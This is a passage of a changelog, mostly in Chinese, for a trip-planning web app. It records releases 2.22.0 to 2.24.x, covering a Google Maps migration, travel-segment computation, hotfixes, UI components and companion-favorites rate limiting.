  顯示鎖頭、multi-pair lookup、no segment + no travel → no pill、first entry
  上方無 pill。
- `tests/unit/timeline-rail-toolbar-pencil.test.tsx` +
  `tests/unit/timeline-rail-inline-expand.test.tsx` — 加 `vi.mock` 攔
  useTripSegments 避免 segments fetch 干擾既有 fetchSpy 斷言。

### Notes

- 純 frontend 變更，no API / migration / backend changes
- v2.24.0 sprint γ phase 完結（α schema + β backend + γ.0 UI scaffold + γ.1 wiring）
- Phase δ（skill files segments path 更新）+ Phase ε（DROP trip_entries.travel_*）
  分離 PR 不阻擋本次 ship

## [2.24.1] - 2026-05-07

**v2.24.0 sprint γ.0：TravelPill tap-switch UI scaffolding（mockup + React component + TDD）。**
TimelineRail 接線（讓使用者實際看到可點 pill）留 γ.1 PR；本次純加 component + dialog
+ tests，zero risk to existing UI。

### Added

- `docs/design-sessions/2026-05-07-travel-pill-tap-switch.html` — mockup-first
  hard gate produced：5 frames covering TravelPill states / mobile bottom sheet /
  transit input / user-mode reset / desktop popover。Self-contained，可 open 預覽
- `src/components/trip/TravelPillDialog.tsx` — segment mode picker dialog。
  Mobile bottom sheet（<760px）+ desktop popover-style modal（≥760px responsive）。
  3 mode options（駕車 / 步行 / 大眾運輸）每個 ≥44px tap target；transit 選中
  展開 number input (1–1440 分鐘)；ARIA dialog + aria-modal + Esc / overlay close。
  Save → apiFetchRaw PATCH `/api/trips/:id/segments/:sid` + 設 `mode_source='user'` +
  dispatch `tp-segment-updated` event 給 parent re-fetch
- `tests/unit/travel-pill-tap-switch.test.tsx` — 15 TDD tests 覆蓋 read-only
  backwards compat / interactive button / 鎖頭 / dialog 開合 / mode 切換 /
  transit min 邊界 / Save PATCH 含正確 body / Esc 關閉 / overlay click 關閉 /
  PATCH fail error / dispatch event

### Changed

- `src/components/trip/TravelPill.tsx` — 加 optional props `segment + tripId +
  fromName + toName`。當提供時 pill 變 button、tap 開 TravelPillDialog；
  `mode_source='user'` 顯示鎖頭 SVG；`auto` 顯示 ▾ affordance；backwards compat
  保留 v2.23 唯讀 div render 當 props 未提供。優先用 `segment.mode/min/distanceM`
  顯示（v2.24.0 SoT），fallback v2.23 `type/min/distanceM` props

### Out of Scope (Phase γ.1)

- TimelineRail 接線：尚未 fetch GET /segments + 傳 segment props 到 TravelPill。
  目前用戶 production UI 仍 render v2.23 唯讀 pill（從 trip_entries.travel_*
  dual-write 來）
- Reset to auto button：mockup frame 4 顯示，需後端 PATCH 擴 modeSource 參數
  才能實現

## [2.24.0] - 2026-05-07

**v2.24.0 trip-segments sprint α + β：新 `trip_segments` first-class entity +
1km Haversine gate 取代 v2.23.x 多層 fallback chain。** Sprint γ（TravelPill
tap-switch UI）+ δ（skill files 改 segments path）+ ε（DROP trip_entries.travel_*）
後續分批進來。

### Why

v2.23.0 切到 Google Routes API 之後 full-trip recompute 撞 Cloudflare Workers
free-tier 50 subrequest/invocation 上限。每對 pair 用 1-2 calls（WALK 試 → 失敗
fallback DRIVE，或 walk >10min 試 TRANSIT）累計 ~94 calls 對 47 pairs 的 trip
直接爆。Japan Google Routes API 沒 transit 數據（已驗證 Tokyo Station→Shinjuku
回 empty `routes` array），TRANSIT path 一直是無效呼叫。

v2.24.0 拔掉 fallback chain，改用本地 Haversine 在叫 Routes API 前算距離：
≤1km → walking + 1 WALK call；>1km → driving + 1 DRIVE call。每對永遠 1 call
不論結果。HuiYun 47 pairs 從 ~94 → ~58 subreq（仍擦邊 50 上限，但 day filter
recompute 永遠安全）。

### Added

- **`trip_segments` table** (migration 0053)：first-class entity 紀錄兩 entry
  之間的交通段。`(from_entry_id, to_entry_id) UNIQUE` + FK CASCADE 對 trips +
  trip_entries。`mode` ∈ {driving, walking, transit}，`mode_source` ∈ {auto, user}
  區分系統算的 vs user 手動覆寫，三 column CHECK constraint 鎖白名單。
- **`GET /api/trips/:id/segments`** — 回傳該行程所有 segments，按 day_num + sort_order
  排序。前端 TimelineRail / TravelPill 用此 list 配對 entry 自行 join。
- **`PATCH /api/trips/:id/segments/:sid`** — user override travel mode。set
  `mode_source='user'` → recompute 不再覆寫此 segment。`mode='transit'` 時 `min`
  必填（手動輸入 0–1440 分鐘，因 Japan 沒 Google API 數據）；driving/walking
  時 min 可選。IDOR 防護：驗 segment.trip_id === URL tripId。
- **`src/server/maps/haversine.ts`** — 純 function 大圓距離（IUGG mean radius
  6,371,008.8m）。0 API call，作為 1km gate pre-check。+ 5 unit tests。

### Changed

- **`POST /api/trips/:id/recompute-travel`** 完全改寫：
  - 1km gate 統一邏輯（self-drive 窗內也吃，短程 walk 比找停車快）
  - 永遠 1 Google Routes call/pair（移除 WALK→TRANSIT→DRIVE fallback chain）
  - 寫 `trip_segments` 為 source of truth + dual-write `trip_entries.travel_*`
    至 Phase ε（既有 React UI 不破）
  - 既有 `mode_source='user'` segment **跳過**，保留 user override
  - `INSERT ... ON CONFLICT DO UPDATE WHERE mode_source='auto'` 防 TOCTOU race：
    並發 recompute 不會撞 UNIQUE atomic fail；且 preload→write 期間若 user PATCH
    過 mode 也不被覆寫
  - 單一 `db.batch()` 寫入所有 upserts（1 subrequest 不論 statement 數）+ 預先
    SELECT existing segments to Map 省 N×D1 query
- **Subrequest budget**：HuiYun day=all ≈ 58 subreq（vs free-tier 50）— **day=N
  filter 永遠安全**（~14 subreq）。Phase ε DROP `trip_entries.travel_*` 後可再
  省 ~47 subreq（legacy entry UPDATE 那段移除）。

### Removed

- `recompute-travel` 的 50ms per-pair throttle（v2.23.15）— 真兇是 CF subreq 上限
  不是 QPS，throttle 不對症。改 1 call/pair 是根本解
- TRANSIT mode 自動算（Japan 沒資料）— user 想要 transit 透過 PATCH segment +
  手動填 min（Phase γ TravelPill tap-switch dialog 給 UI）
- WALK→TRANSIT→DRIVE fallback chain（recompute-travel 整段砍）

## [2.23.15] - 2026-05-07

**hotfix: full-trip recompute 21 errors → throttle Routes API per-pair** —
v2.23.14 後 per-day recompute 全綠 (Day 5/6/7 各 9/9/3 pairs 0 errors)，但 full
trip 一次跑就 26 pairs / 21 errors。判斷是 Routes API per-second QPS 限制 —
HuiYun 7 days × 6-9 pairs × 1-2 calls = ~80 calls burst 觸發 429。

### Fixed

- `recompute-travel.ts`：每對 pair 處理完加 50ms `setTimeout` throttle。
  保持 < 20 calls/sec，遠低於 Routes API per-second 限制
- `errors_detail` 改 capture `AppError.detail`（真實 upstream message 如 "Routes 429"），
  而非 catalog default "Google Maps 服務暫時無法回應"
- Trade-off：full-trip recompute 多 ~5 sec latency（80 pairs × 50ms = 4s），可接受

## [2.23.14] - 2026-05-07

**hotfix: entry.time time-range format → recompute Invalid time value** —
v2.23.13 debug instrumentation 暴露 root cause。`entry.time` 實際格式是
`"HH:MM-HH:MM"` (time range)，不是 single `HH:MM`。

`entryDateTime()` naive 組 `${date}T${time}:00` →
`"2026-07-29T12:10-12:40:00"` → invalid ISO → `new Date(...).toISOString()` throws
`Invalid time value`。每對自駕區間外 + walk >10min 的 pair 都 hit TRANSIT path 然後
這行 throw → outer catch → error count++。

### Fixed

- `recompute-travel.ts entryDateTime()`：parse time range，取起始 `HH:MM`。
  invalid format → return null（fallback default mode）
- `errors_detail` field 保留（v2.23.15 觀察一週後 remove）

## [2.23.13] - 2026-05-07

**debug: recompute response 加 `errors_detail`** — v2.23.10/11/12 三輪 fix 後
仍有 ~50% pairs error。猜不到 root cause，加 per-pair error message capture
方便診斷。

### Changed

- `recompute-travel.ts` response 加 `errors_detail: [{ entryId, message }]`，
  每 pair fail 的 error.message 切 200 char。debug 後 v2.23.14 會 remove。

## [2.23.12] - 2026-05-07

**hotfix: zero-distance pair (相同 lat/lng) → recompute fail** — v2.23.11 ship 後
okinawa-Ray 仍 19 errors / okinawa-HuiYun 41 errors。Routes API 對相同 lat/lng
pair 回 `{duration:"0s"}` 缺 `distanceMeters` 欄，computeRoute 嚴格檢查
`typeof distanceMeters === 'number'` → fail。

Okinawa trips 多有「午餐/晚餐/購物」共用前一 entry 的 lat（例如 PARCO CITY 商場
裡的 lunch+shopping 兩個 entry），全部 error。

### Fixed

- `src/server/maps/google-client.ts computeRoute()`：drop 嚴格 distanceMeters
  存在性檢查，缺欄位視為 distance=0（zero-distance pair 是合法輸出）

## [2.23.11] - 2026-05-07

**hotfix: WALK fail → fallback DRIVE last resort** — v2.23.10 修 TRANSIT 後仍見
okinawa-Ray Day 2 4 errors。Routes API WALK 對長距離 (那霸→恩納 50km / 跨島)
也回 empty。

### Fixed

- `recompute-travel.ts`：WALK call 加 inner try-catch。失敗 → DRIVE last
  resort，誠實 mark mode='driving'。non-self-drive trip 用戶仍能看到「開車要多久」
  當參考。
- 完整 fallback chain（非自駕區間）：
  1. WALK → ≤10min: walking
  2. WALK ok 但 >10min → TRANSIT → 失敗 fallback walking
  3. WALK fail（跨島/超 50km）→ DRIVE last resort

## [2.23.10] - 2026-05-07

**hotfix: Routes API TRANSIT 對 Tokyo 吐 empty → recompute 全 error** —
v2.23.9 ship 後 prod smoke 暴露 regression：okinawa-Ray Day 2 6 對 pair，2 succeed
(WALK ≤10min) + 5 fail (走路 >10min 落入 TRANSIT path → empty `{}` → fail throws)。

### Root cause

Routes API TRANSIT mode 對 Tokyo 主站對主站都吐 `{geocodingResults:{}}` 空回。可能：
- Routes API on this Cloud project 沒 enable TRANSIT mode
- 需 enable 舊 Directions API 或專屬 TRANSIT SKU
- 區域 transit data 缺漏

`computeRoute()` 的 polyline 必填檢查讓 TRANSIT empty 立刻 fail()，
recompute-travel 的 try-catch 把它計入 `error` count，不寫 entry。

### Fixed

- `recompute-travel.ts`：TRANSIT call wrap 額外 try-catch。失敗 → fallback
  到 walk result 並 mark mode='walking'（誠實 report walking time，不擋 recompute）
- v2.24.0 真要 enable TRANSIT 得確認 Cloud project APIs + SKU 設定

## [2.23.9] - 2026-05-06

**feat: self-drive trip + per-pair travel mode + 變更 POI** — 用戶 sprint：
(1) 新增行程加自駕選項 + 取車/還車時間 + 取/還車地點 (2) recompute 改 per-pair
mode：自駕區間 → DRIVE / 區間外走路 ≤10min → WALK / 超過 → TRANSIT
(3) timeline row 加「變更 POI」 action。

### Added

- migration `0052_trips_self_drive.sql`：trips 加 5 cols (self_drive_enabled
  + 4 nullable text/datetime fields) + partial index。全 nullable 支援後補。
- `functions/api/trips.ts` POST + `functions/api/trips/[id].ts` PATCH ALLOWED
  +5 self-drive fields
- `functions/api/trips/[id]/recompute-travel.ts` 大改：per-pair mode logic。讀
  trip self_drive 區間 + 每對 pair 的 entry datetime → 決定 DRIVE / WALK /
  TRANSIT。WALK ≤10min threshold；超過時 2nd Routes call TRANSIT。response 加
  `mode_breakdown` + `self_drive` summary。
- `src/server/maps/google-client.ts` `computeRoute` 加 optional `departureTime`
  param（TRANSIT mode 必須帶才有 schedule）
- `src/pages/NewTripPage.tsx` 加 self-drive section：toggle + 4 inputs
  （datetime-local + text）
- `src/pages/EditTripPage.tsx` 同上 + 後補 PATCH diff 邏輯
- `src/types/trip.ts Trip` interface +5 self-drive fields (camelCase API shape)
- `src/pages/ChangePoiPage.tsx` 新頁 — search/favorites 雙 tab，single-select
  → PUT `/trips/:id/entries/:eid/poi-id` (find-or-create OR existing poi_id mode)
- `functions/api/trips/[id]/entries/[eid]/poi-id.ts` PUT 加 find-or-create mode：
  body 接 `{ name, lat, lng, source }` 時自動建 POI 並重掛 entry，title 同步更新
- `src/components/trip/TimelineRail.tsx` row action 加「變更 POI」 button →
  navigate `/trip/:id/stop/:eid/change-poi`
- Route `/trip/:tripId/stop/:entryId/change-poi`

### Cost impact

- 自駕模式 entries：1 Routes call/pair (DRIVE)，同舊
- 非自駕區間 entries：1-2 calls/pair (WALK 或 WALK+TRANSIT)
- Quota 5000/day 仍夠 (典型 trip ≤80 pairs)

## [2.23.8] - 2026-05-06

**feat: trip TitleBar 加景點 退役 → 探索 + 探索 POI 卡可選收藏 OR 直接加入行程** —
用戶 IA 重構：(a)「加景點」 button 從 trip TitleBar 退役改「探索」 → /explore
(b) 探索 POI 卡並排 ❤ 收藏 + ➕ 加入行程 (Plan B：直接走加入行程頁無需先收藏)。

### Changed

- `TripsListPage.tsx:1125-1143` TitleBar action「加景點」→ 「探索」 → navigate
  `/explore`. Icon: plus → search. testid: trip-add-stop-trigger →
  trip-explore-trigger
- `ExplorePage.tsx` POI card 加 ➕ 加入行程 button 並排 ❤；click 帶 POI query
  params navigate `/add-to-trip?place_id=X&name=Y&lat=Z&lng=W&address=A&category=C`
- `AddPoiFavoriteToTripPage.tsx` 加 direct mode：
  - 無 :id route param → 從 query params 解 POI（place_id/name/lat/lng/address/category）
  - 載入只打 `/my-trips`（跳過 favorites fetch）
  - submit 走 `POST /api/trips/:tripId/days/:dayNum/entries` 直建 entry，
    fire-and-forget recompute travel（同 v2.23.1 AddStopPage pattern）
  - goBack fallback 改 `/explore`（vs favorite mode 的 `/favorites`）
- `entries/main.tsx` 加 route `/add-to-trip` → AddPoiFavoriteToTripPage（同 component
  雙 mode）
- `tests/e2e/add-stop-page.spec.js` + `qa-flows.spec.js` 改用 direct URL
  goto AddStopPage（trip-add-stop-trigger testid 已退役）

### Backward compat

- AddStopPage 仍保留：route `/trip/:id/add-stop?day=N` 仍 reachable via
  deep-link，trip TitleBar 不再 link。`tripPageRef.openAddStop()` API 也保留。
- 既有 `/favorites/:id/add-to-trip` favorite mode 完全不動。

## [2.23.7] - 2026-05-06

**hotfix: ExplorePage 三個用戶反饋串連 + days endpoint contract drift** — 用戶反饋
連續三件：(1)「探索」TitleBar 缺左上返回；(2)「加入行程頁」選 trip 後 day dropdown
顯「該行程沒有天數」；(3)「探索無法搜尋」。

### Root cause

1. `ExplorePage` TitleBar 未傳 `back` prop。`/explore` 自 v2.21.0 是 secondary entry
   (從 `/favorites` 進)，需返回 affordance — mockup section 18 line 7289+7368 也漏。
2. `AddPoiFavoriteToTripPage` line 264 打 `apiFetch('/trips/${tripId}')` 期望 `data.days`，
   但 `/api/trips/:id` 只回 trip metadata（id/name/owner/...）— 無 days 欄位。獨立 endpoint
   是 `/api/trips/:id/days`（回 array）。Contract drift 從 v2.22.0 沒抓到，因 test mock
   也錯誤 stub `{ days: [...] }` 對應同一個 endpoint。
3. `ExplorePage` line 673 client-side filter `p.address.includes(region)` —「東京」中文
   vs Google 回的英文 address「Tokyo, Japan」永遠 mismatch → 全部 results 被過濾掉 →
   看起來「無法搜尋」。Server-side locationBias (v2.23.4) 已做城市級 bias，client 重複過濾
   只會壞掉。

### Fixed

- `ExplorePage`：TitleBar 加 `back={goBack}` + `backLabel="返回收藏"`，walk `useNavigateBack('/favorites')`
- `AddPoiFavoriteToTripPage` line 264：改打 `/trips/${tripId}/days` 並讀 array
- `ExplorePage` line 673：drop region client filter（locationBias server-side 處理），
  保留 category filter
- `ExplorePage`：stale toast「Nominatim 暫時無法連線」→「搜尋失敗，請稍後再試」
- 同步更新 mockup `docs/design-sessions/terracotta-preview-v2.html` Section 18 desktop +
  compact frame 加 `.tp-titlebar-back` button
- `DESIGN.md` L181 記載 `/explore` TitleBar back button 規範
- 修 3 個 sibling test mock（form/states/layout）對齊新 days endpoint

## [2.23.6] - 2026-05-06

**hotfix: travel pill 不顯示距離 + recompute 後 pill 不渲染** — 用戶 prod 截圖
反饋：行程內 segment 只顯示「6 min」，沒有 km 距離；且 v2.23.0 後新算的 segment
（如 QA test trip）pill 直接不渲染。

### Root cause

1. `TravelPill` props 從來只有 `{type, desc, min}` — 從沒接 distance
2. `assembleDay` (functions/api/trips/[id]/days/_merge.ts:128) 用
   `e.travel_type ? {...} : null` gate travel object，但 `recompute-travel.ts`
   UPDATE 只寫 `travel_distance_m / travel_min / travel_source`，從不寫
   `travel_type`。新算的 segment 永遠 `travel_type=NULL → travel=null → pill
   不渲染`。
3. legacy entries (v2.19.x 時代) 有 `travel_type='car'` + `travel_min` 但
   `travel_distance_m=NULL`，pill 顯示分鐘但沒有 km

### Fixed

- `recompute-travel.ts` UPDATE statement 加 `travel_type = COALESCE(travel_type, ?)`
  用 trip.default_travel_mode 當 fallback。COALESCE 保留人工選擇（火車/步行 etc.）
- `_merge.ts assembleDay`：travel object 不再 gate 於 travel_type；只要
  `travel_type / travel_min / travel_distance_m` 任一非 NULL 就 surface。
  type 預設 `'car'`。回傳新增 `distance_m + source` 欄位
- `src/types/trip.ts Travel` 加 `distance_m + source` 欄位
- `src/components/trip/TimelineEvent.tsx TravelData` 加 `distance_m`
- `src/components/trip/TravelPill.tsx` 加 `distanceM` prop +
  `formatDistance()` helper：≥1km → "X.X km"、<1km → rounded 50m → "Y00 m"
- `TimelineRail` 把 `entry.travel.distance_m` 透給 `<TravelPill>`
- `tests/unit/travel-pill.test.tsx` 加 4 個 distance display case (11 tests total)

### Known limitation（待 v2.24.0 sprint）

「加入行程」flow 在 AddStopPage 的 search/favorites tab 沒 startTime/endTime
input，只有 custom tab 有。`AddPoiFavoriteToTripPage` 是唯一帶完整時間 form 的
canonical page。下個 sprint 統一 add-to-trip flow 走同一頁。

## [2.23.5] - 2026-05-06

**hotfix: search cache key 用 raw city 區分** — v2.23.4 ship 後 prod smoke：
`region=東京` 正確吐東京拉麵，但 `region=沖繩` 接著查也吐同一批東京資料。
原因：`region` normalize 成 ISO（`'東京'/'沖繩' → 'JP'`），cache key 用 ISO 後
兩個城市共用同一 row。`region=東京` 先 fetch 寫 cache，`region=沖繩` 同一
24h 內 hit cache → 拿到東京 results。

### Fixed

- `functions/api/poi-search.ts` 拆兩個變數：`region`（送 Google 的 ISO）+
  `cacheKey`（D1 cache 用 raw city 字串）。`getCachedSearch` / `setCachedSearch`
  改用 `cacheKey` → 不同 city 不撞 cache row
- 同 PR 一次性 nuke prod `pois_search_cache` 全表（209 rows）— v2.23.3 殘留
  資料含台灣 IP fallback 結果，留著會持續污染 24h

## [2.23.4] - 2026-05-06

**hotfix: regionCode 不夠強 — 改 locationBias circle 鎖城市** — v2.23.3 ship 後
prod smoke test：`region=JP&q=拉麵` 在台灣 IP 上還是吐 5 筆台灣拉麵店。Google
Places API 文檔明寫 `regionCode` 「only affects ranking, does not restrict」—
City-level bias 必須走 `locationBias { circle: { center, radius } }`。

### Fixed

- `src/lib/maps/region.ts` 改回 city → `LocationBiasCircle` mapping（lat/lng +
  radiusMeters），覆蓋 JP / KR / TW / HK / MO / TH / SG / MY / VN / ID / PH 主要
  城市。Tokyo 35km radius、沖繩 50km、京都 25km 等
- `src/server/maps/google-client.ts` `searchPlaces()` 加 optional `locationBias`
  參數，body 帶 `locationBias.circle.center.{lat,lng} + radius`
- `functions/api/poi-search.ts` 收 `region` query param 後雙模式：
  - city 中文 → `regionToLocationBias()` → 強制 city-level bias 傳 locationBias
  - ISO 2-char → fallback 用 regionCode 弱 ranking 提示（v2.23.3 backward compat）
- `regionToApiParam()` 新 helper：frontend 把 raw city 中文傳給 API（不再做 ISO
  轉換）。「全部地區」→ undefined，URL 略過參數
- `AddStopPage` + `ExplorePage` 改用 `regionToApiParam`
- 測試擴增至 21 case 守 mapping + locationBias 中心點 + API param 規範

## [2.23.3] - 2026-05-06

**hotfix: 篩選東京搜尋出 Taipei 結果** — `usePoiSearch` hook 從不接受 / 不傳
`region` 參數給 `/api/poi-search`，所以 AddStopPage / ExplorePage 上的 region pill
（「東京 / 沖繩 / 首爾 / 台南」）只是裝飾。Google Places `regionCode` 沒收到 →
fallback 用 caller IP（台灣）→ Taipei results。

### Fixed

- `src/hooks/usePoiSearch.ts` 加 `region?: string` 入口，append `&region=` 到 fetch URL，
  納入 effect deps（region 換時 re-fetch）
- `src/lib/maps/region.ts`（新）city 中文 → ISO alpha-2 country code mapping。
  涵蓋 JP / KR / TW / HK / MO / TH / SG / MY / VN / ID / PH。
  `'全部地區'` / 未收錄 city → undefined（保留 caller-IP fallback 舊行為）
- `src/pages/AddStopPage.tsx` + `src/pages/ExplorePage.tsx` 用新 helper 把 region 中文
  轉 ISO 傳到 hook / API
- 新測試 `tests/unit/region-to-country-code.test.ts` 7 個 case 守住 mapping

### Limitation

`regionCode` 只認 country level — 「東京 vs 京都」皆映射到 JP，無 city-level
bias。City 級別 bias 需走 `locationBias circle` 帶 lat/lng（v2.24.0 enhancement）。

## [2.23.2] - 2026-05-06

**hotfix: enrich.ts 漏寫 lat/lng/address/phone/hours** — v2.23.0 backfill 後驚覺
185 個 POI 拿到 `place_id` 但 `lat/lng` 全是 NULL。recompute-travel 在 trip-a7df
（東京都 + 青森縣）回傳 `pairs_computed: 0` 即源於此：JOIN `trip_entries` →
`pois` 雖找到 row，但 `lat IS NULL` 導致 segment 被 skip。

### Fixed

- `functions/api/pois/[id]/enrich.ts` UPDATE statement：原本只寫
  `rating / status / status_reason / status_checked_at / last_refreshed_at`，
  漏掉 Place Details 回的 `lat / lng / address / phone / weekday_descriptions`。
  改為用 `COALESCE(?, lat)` 等保留人工編輯值的同時 backfill 新欄位。
- 對既有 185 個 backfilled POIs 執行 re-enrich pass 補齊座標 → recompute-travel
  會在下次 trip view 觸發（或手動 POST 端點）。

## [2.23.1] - 2026-05-06

**hotfix: 新增景點重算 travel time** — v2.23.0 prod testing 暴露 pre-existing bug：
AddStopPage `handleConfirm` 只傳 `{ title, note }` 給 `POST /entries`，drop 掉 search
result 的 `lat/lng`，導致 `findOrCreatePoi` 建出無座標的 POI；加完景點也沒 trigger
`/api/trips/:id/recompute-travel`，所以 travel pill 一直空白。

### Fixed

- `src/pages/AddStopPage.tsx` `handleConfirm`：
  - search tab payload 加 `lat / lng / source: 'google'`（從 PoiSearchResult 拿）
  - favorites tab payload 加 `lat / lng / source: 'favorite'`（從 PoiFavoriteRow.poiLat/poiLng 拿，backend 已有 deepCamel 過的 `poi_lat`/`poi_lng`）
  - POST entries 完成後 fire-and-forget `POST /api/trips/:id/recompute-travel?day=N`，
    UI 立即返回 trip view，travel pill 在 server 算完後 refresh
- `PoiFavoriteRow` interface 加 `poiLat?` + `poiLng?`（backend 早就回，前端 type 沒同步）

## [2.23.0] - 2026-05-06

**Google Maps Platform 全套切換** — OSM Nominatim + Mapbox + ORS + Leaflet + Haversine
全部 ripped out，no fallback。亞洲 POI search 從 Asia-weak OSM 換成 Google Places API
(New v1)，UI 從 Leaflet → Google Maps JS API，polyline 從 Mapbox → Google Routes v2。
配 D1 24h cache + monthly $200 budget kill switch (90/50 hysteresis) + POI lifecycle
(active/closed/missing) + 30 天 refresh + Telegram alert。Big Bang 1 PR / 9 commits /
~6700 changed lines。Pre-merge gates：/autoplan APPROVED WITH OVERRIDES + /simplify pass
+ /review pass + 1384 unit tests pass + tsc clean。

### Added

- server-side Google client `src/server/maps/google-client.ts` (Places + Routes + GoogleBusinessStatus union, no fallback per P11)
- D1 cache `src/lib/maps/cache.ts` (24h TTL + cleanupExpiredCache via daily cron)
- kill switch `functions/api/_maps_lock.ts` (10s in-memory cache + setLockState atomic UPSERT)
- 8 admin endpoints `functions/api/admin/{maps-lock,maps-unlock,backfill-status,maps-settings,quota-estimate,pois-pending-place-id,pois-due-refresh,cache-cleanup}.ts` (requireAdmin gate + audit_log)
- trip POI health `/api/trips/:id/health` (versioned response shape, GROUP BY 避 N+1)
- 3 React 元件 `<PoiStatusBadge>` / `<TripHealthBanner>` / `<MapSkeleton>` (對齊 DESIGN.md tp-badge primitive，禁 emoji + 禁 strikethrough，過 no-emoji-icons.test.ts CI gate)
- 3 mac mini cron scripts (initial backfill 50/day + 30d refresh + quota monitor with hysteresis)
- Migration 0051 (place_id + 4 lifecycle cols + pois_search_cache + app_settings + 3 indexes; forward-only + INSERT OR IGNORE idempotent)
- 6 new test files (90 tests total: poi-status-badge / trip-health-banner / map-skeleton / google-client / maps-lock / shared __mocks__/google-maps.ts)
- npm scripts `backfill:google` / `refresh:google` / `quota:google`
- deps `@googlemaps/js-api-loader ^2.0` + `@types/google.maps ^3.64`

### Changed

- `functions/api/poi-search.ts` — OSM Nominatim → Google Places Text Search + cache + kill switch
- `functions/api/route.ts` — Mapbox Directions → Google Routes v2 (Haversine fallback removed per P11/T13)
- `functions/api/pois/[id]/enrich.ts` — 4-vendor OSM chain → 單一 Place Details call (business_status → status enum)
- `functions/api/trips/[id]/recompute-travel.ts` — ORS+Haversine → Google Routes per pair
- `src/components/trip/OceanMap.tsx` — Leaflet → Google Maps JS rewrite (700 LOC) + SymbolPath.CIRCLE + state-keyed lookup table
- `src/components/trip/MapFabs.tsx` — preset 街道/衛星/地形 → 路線圖/衛星/混合 (Google MapTypeId)
- `src/hooks/useGoogleMap.ts` (new) replaces `useLeafletMap` (setOptions + importLibrary + reduced-motion)
- `src/hooks/useRoute.ts` — null on backend 502/503 (no Haversine fallback)
- `src/hooks/usePoiSearch.ts` — schema guard `osm_id` → `place_id`
- `src/types/poi.ts` — osm_id (number) → place_id (Google ChIJ string) + business_status union
- 6 page files osm_id → place_id rename + L.Map → google.maps.Map type
- 11 tp-* SKILL.md files (× .claude + .codex = 22 syncs) — rating/hours/business_status/phone 來源統一 Place Details API (canonical curl block 在 tp-shared/references/poi-spec.md)
- `functions/api/_errors.ts` + `src/types/api.ts` — MAPS_LOCKED (503) + MAPS_UPSTREAM_FAILED (502) error codes
- `scripts/_lib/cron-shared.ts` (new) — OAuth client_credentials minting + token cache + retry-on-401

### Removed

- `src/server/osm/{nominatim,overpass,opentripmap,wikidata}.ts` (OSM POI enrichment)
- `src/server/poi/enrich.ts` (replaced by Place Details direct call)
- `src/server/routing/ors.ts` + `src/server/travel/compute.ts` (Haversine + ORS)
- `src/hooks/useLeafletMap.ts`
- `scripts/poi-enrich-batch.ts` (replaced by `google-poi-initial-backfill.ts`)
- `leaflet` + `@types/leaflet` npm deps
- `MAPBOX_TOKEN` + old `VITE_GOOGLE_MAPS_API_KEY` CF Pages secrets (renamed to VITE_GOOGLE_MAPS_BROWSER_KEY)
- 3 obsolete `reverseGeocode` tests (dead export — no /api/geocode endpoint)

### Fixed

- Migration 0051 INSERT not idempotent → INSERT OR IGNORE (re-apply safe)
- `useRoute.ts` Haversine fallback defeating P11/T13 contract → null on failure
- 4 obsolete `vi.mock useLeafletMap` no-op stubs → useGoogleMap stubs (false-green coverage)
- `reverseGeocode` dead export + URL-query key exposure → removed entirely

## [2.22.1] - 2026-05-05

**poi-favorites-rename simplify pass — helper extraction + dead code + perf nits** —
Internal cleanup riding on top of v2.22.0。零行為變化，1378 unit + 42 integration + 22
companion-resolver 全綠。

### Changed

- **`functions/api/_companion.ts`** 抽出 `pickFavoriteRateLimitBucket` + `assertFavoriteOwnership`
  shared helpers，3 個 handler（`poi-favorites.ts` / `[id].ts` / `[id]/add-to-trip.ts`）的
  重複 rate-limit bucket selection + ownership check 縮成單行呼叫。
- 2 個 handler 本地 `rateLimitedResponse` helper 改用既有 `buildRateLimitResponse` from
  `functions/api/_errors.ts`。
- `_audit.ts` 把 `CompanionFailureReason` union 搬到此處宣告，`logAudit.companionFailureReason`
  從 `string` narrow 成 union；`_companion.ts` re-export 維持 import compatibility。
- `PoiFavoritesPage.tsx`：REGIONS 改 module-level constant + 用 Map memoize `deriveRegion`
  per row（原本 `regionCounts` + `filteredFavorites` 兩處各跑一次 7 條 regex per row）。
- `usePullToRefresh.ts`：`refreshing` 改用 ref 同步，主 effect deps 不再含 `refreshing`，
  避免 listener 在每次 refresh toggle 時 re-attach。`setPullPx(0)` 三處加 `pullRef.current !== 0`
  guard，touchmove 60Hz 觸發路徑避免無變化的 re-render。
- `AddPoiFavoriteToTripPage.tsx`：`POI_TYPE_LABEL` 移到 `src/lib/poiCategory.ts` 統一
  zh-TW labels；nested ternary `err.message` 收斂成單層。
- 兩個 429 rate-limit response 透過 `buildRateLimitResponse` 多帶 `cache-control: no-store`
  header（避免下游 cache 把 retry-after 響應留住）；既有 `Retry-After` 行為不變。

### Removed

- `_companion.ts:resolveCompanionUserId` dead `typeof requestId !== 'number'` 檢查
  （TS narrows `number | null` 後此分支 unreachable；`Number.isInteger` 與 `requestId <= 0`
  涵蓋 case G 的 1.5 / -5 / 0 測試）。
- `PoiFavoritesPage.tsx` 冗餘 `deletingIds` state（與 `selectedIds` 在刪除流程中等價）+
  rebuild selectedIds 的冗餘 useEffect（`handleDeleteSelected` finally block 已 clear）。
- `_companion.ts` + `poi-favorites.ts` 23 行 + 20 行 release-note 風格 preamble，留 fail-closed
  rationale 與 rate-limit bucket key contract。

## [2.22.0] - 2026-05-04

**poi-favorites-rename — saved_pois → poi_favorites + companion mapping infrastructure** —
Hard cutover rename 統一 D1 / API / frontend / skill / doc 命名，並補上 companion 路徑
（旅伴請求自動加入收藏）所需的三 gate 真實認證、原子 rate limit、replay 防護、結構化
失敗 log。Closes 6 critical findings from autoplan + request 181 痛點。

### Added

- **Companion mapping helper** (`functions/api/_companion.ts`): `resolveCompanionUserId`
  + `requireFavoriteActor`，4 個 endpoint 共用。三 gate（`X-Request-Scope` header +
  OAuth `companion` scope + `clientId === env.TP_REQUEST_CLIENT_ID`）+ guarded UPDATE
  atomic claim trip_requests.status。失敗統一寫 `audit_log.companion_failure_reason`
  enum（`self_reported_scope` / `client_unauthorized` / `invalid_request_id` /
  `status_completed` / `submitter_unknown` / `quota_exceeded`），client 維持 401 uniform
  message。
- **`companion_request_actions` 表** (migration 0050): UNIQUE(request_id, action) 防
  同 requestId 灌爆 favorites pool。同 request 第 2 次同 action → 409
  `COMPANION_QUOTA_EXCEEDED`。
- **`audit_log.companion_failure_reason` 欄位** (migration 0050 ADD COLUMN nullable):
  server 端 differentiated log（dev 從 D1 query 區分 root cause），client 不洩漏 oracle。
- **`RATE_LIMITS.POI_FAVORITES_WRITE` preset**（10/min, 60s lockout）+ companion bucket
  獨立 key (`poi-favorites-post:companion:${requestId}` vs `poi-favorites-post:user:${userId}`)
  防 companion 攻擊耗光 user web quota。
